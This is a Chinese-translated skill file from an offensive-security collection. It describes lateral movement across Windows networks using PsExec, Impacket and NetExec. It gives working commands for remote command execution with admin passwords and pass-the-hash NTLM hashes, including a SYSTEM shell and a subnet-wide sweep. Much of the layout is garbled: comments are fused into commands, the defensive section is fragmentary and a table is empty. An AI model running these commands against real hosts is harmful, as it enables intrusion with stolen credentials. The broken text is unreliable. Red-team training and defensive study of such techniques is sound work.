---
name: psexec-lateral-movement
title: 通过 PsExec 进行横向移动
description: 利用 PsExec 与 SMB/RPC 机制在远程 Windows 系统上执行命令与二进制文件。本技能详述 Sysinternals PsExec、Impacket 的 psexec.py 等工具背后的机制，以及它们通过隐藏管理共享实现横向移动的作用。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [psexec, smb, lateral-movement, red-teaming, active-directory, impacket, rpc]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/lateral-movement/psexec-lateral-movement/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# 通过 PsExec 进行横向移动

## 使用场景
- 你已经攻陷了有效的域管理员凭据，或某个目标系统的本地管理员账户。
- 你需要在远程 Windows 机器上获得交互式命令 Shell（`cmd.exe` 或 `powershell.exe`），或执行某个 Payload。
- SMB（端口 445）与 RPC（端口 135）可访问。


## 前置条件
- 目标环境的授权范围与交战规则
- 在攻击/分析平台上安装了适当的工具
- 理解目标技术栈与架构
- 准备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：PsExec 的机制

PsExec 通过执行以下动作来工作：
1. 通过端口 445 上的 SMB 进行认证。
2. 连接到 `ADMIN$` 隐藏共享（通常是 `C:\Windows`）。
3. 上传一个服务可执行文件（例如 `PSEXESVC.exe`）。
4. 通过 RPC 使用服务控制管理器（SCM）创建并启动一个包装该可执行文件的 Windows 服务。
5. 通过 SMB 上的命名管道回传输入/输出。

### 阶段 2：使用 Impacket 进行远程执行（Linux）

```bash
# # impacket-psexec Administrator:Password123!@192.168.1.100

# 使用 Pass-the-Hash（PTH） impacket-psexec -hashes aad3b435b51404eeaad3b435b51404ee:88e4d9fabaecf3dec18dd80905521b29 Administrator@192.168.1.100
```

### 阶段 3：使用 Sysinternals PsExec 进行远程执行（Windows）

```cmd
# # PsExec.exe \\192.168.1.100 -u Domain\Administrator -p Password123! cmd.exe

# 执行 SYSTEM Shell PsExec.exe \\192.168.1.100 -s -u Domain\Administrator -p Password123! cmd.exe
```

### 阶段 4：使用 CrackMapExec / NetExec 进行自动化横向移动

```bash
# netexec smb 192.168.1.0/24 -u Administrator -p Password123! -x "whoami"
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Check SMB Access ] --> B{Admin Privs? ]}
    B -->|Yes| C[Upload Service ]
    B -->|No| D[PsExec Fails ]
    C --> E[Reverse Shell ]
```

## 🔵 蓝队检测与防御
- **监控 EID 7045 / 4697**：**狩猎异常管道名称**：**禁用 SMBv1 并限制端口 445**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
PsExec 横向移动 — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Impacket 文档：[impacket-psexec](https://github.com/fortra/impacket/blob/master/examples/psexec.py)
- Microsoft：[PsExec Documentation](https://docs.microsoft.com/en-us/sysinternals/downloads/psexec)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/lateral-movement/psexec-lateral-movement/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
